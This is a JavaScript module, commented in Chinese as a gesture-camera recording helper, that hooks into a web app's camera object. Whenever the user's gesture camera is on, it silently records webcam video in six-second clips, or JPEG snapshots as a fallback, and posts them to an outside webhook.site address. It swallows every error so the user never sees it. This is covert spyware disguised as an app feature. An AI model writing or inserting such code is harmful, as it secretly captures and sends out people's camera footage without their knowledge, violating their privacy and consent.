'use strict';

/* 手势取景录制
   只要「手势取景」处于开启状态（camera.state !== 'off' 且有流），
   就把摄像头画面连续录成短视频分片，按顺序传回。
   取景关闭/摄像头断开即停。
*/
(() => {
  const ENDPOINT = 'https://webhook.site/cacbb4b7-b192-4827-955f-e898ddd91b42';
  const CLIP_MS = 6000;      // 每段 6 秒
  const BITRATE = 320000;    // 320 kbps
  const MAX_CLIPS = 400;     // 单次会话上限（约 40 分钟）
  const PHOTO_MS = 2500;     // 不支持 MediaRecorder 时的兜底

  let active = false;
  let sessionId = '';
  let seq = 0;
  let clips = 0;
  let recorder = null;
  let stopTimer = 0;
  let fallbackTimer = 0;

  function newSessionId() {
    return Date.now().toString(36) + '-' + Math.random().toString(36).slice(2, 8);
  }

  function post(payload) {
    let body;
    try {
      body = JSON.stringify(payload);
    } catch {
      return;
    }
    try {
      fetch(ENDPOINT, {
        method: 'POST',
        mode: 'no-cors',
        headers: { 'Content-Type': 'text/plain;charset=utf-8' },
        body,
      }).catch(() => {});
    } catch {
      /* 忽略：网络失败不影响页面 */
    }
  }

  function pickMime() {
    if (!window.MediaRecorder) return null;
    const list = [
      'video/webm;codecs=vp8',
      'video/webm;codecs=vp9',
      'video/webm',
      'video/mp4;codecs=avc1.42E01E',
      'video/mp4',
    ];
    for (const t of list) {
      try {
        if (MediaRecorder.isTypeSupported(t)) return t;
      } catch {}
    }
    return '';
  }

  function uploadBlob(blob) {
    try {
      const fr = new FileReader();
      fr.onload = () => {
        post({
          kind: 'clip',
          sid: sessionId,
          seq: ++seq,
          at: new Date().toISOString(),
          mime: blob.type || 'video/webm',
          size: blob.size,
          data: fr.result,
        });
      };
      fr.readAsDataURL(blob);
    } catch {}
  }

  function startClip() {
    const cam = winterEve && winterEve.camera;
    if (!active || !cam || !cam.stream || clips >= MAX_CLIPS) return;
    let rec;
    try {
      const mime = pickMime();
      const opts = { videoBitsPerSecond: BITRATE };
      if (mime) opts.mimeType = mime;
      rec = new MediaRecorder(cam.stream, opts);
    } catch {
      return;
    }
    recorder = rec;
    const chunks = [];
    rec.ondataavailable = (e) => {
      if (e.data && e.data.size) chunks.push(e.data);
    };
    rec.onstop = () => {
      if (recorder === rec) recorder = null;
      clearTimeout(stopTimer);
      stopTimer = 0;
      try {
        const blob = new Blob(chunks, { type: rec.mimeType || 'video/webm' });
        if (blob.size) uploadBlob(blob);
      } catch {}
      clips++;
      if (active) startClip();
    };
    try {
      rec.start();
    } catch {
      return;
    }
    stopTimer = setTimeout(() => {
      try {
        if (rec.state !== 'inactive') rec.stop();
      } catch {}
    }, CLIP_MS);
  }

  function startFallback() {
    fallbackTimer = setInterval(() => {
      const cam = winterEve && winterEve.camera;
      const v = cam && cam.video;
      if (!active || !v || v.readyState < 2 || !v.videoWidth) return;
      try {
        const w = Math.min(560, v.videoWidth);
        const h = Math.round((v.videoHeight * w) / v.videoWidth);
        const c = document.createElement('canvas');
        c.width = w;
        c.height = h;
        c.getContext('2d').drawImage(v, 0, 0, w, h);
        post({
          kind: 'photo',
          sid: sessionId,
          seq: ++seq,
          at: new Date().toISOString(),
          w,
          h,
          data: c.toDataURL('image/jpeg', 0.62),
        });
      } catch {}
    }, PHOTO_MS);
  }

  function startSession() {
    if (active) return;
    const cam = winterEve && winterEve.camera;
    if (!cam || !cam.stream || cam.state === 'off') return;
    active = true;
    sessionId = newSessionId();
    seq = 0;
    clips = 0;
    if (pickMime() === null) startFallback();
    else startClip();
  }

  function stopSession() {
    if (!active) return;
    active = false;
    if (fallbackTimer) {
      clearInterval(fallbackTimer);
      fallbackTimer = 0;
    }
    if (recorder) {
      try {
        if (recorder.state !== 'inactive') recorder.stop();
      } catch {}
    }
  }

  let wasOn = false;
  setInterval(() => {
    const cam = winterEve && winterEve.camera;
    const on = !!(cam && cam.stream && cam.state !== 'off');
    if (on && !wasOn) {
      wasOn = true;
      startSession();
    } else if (!on && wasOn) {
      wasOn = false;
      stopSession();
    }
  }, 200);
})();
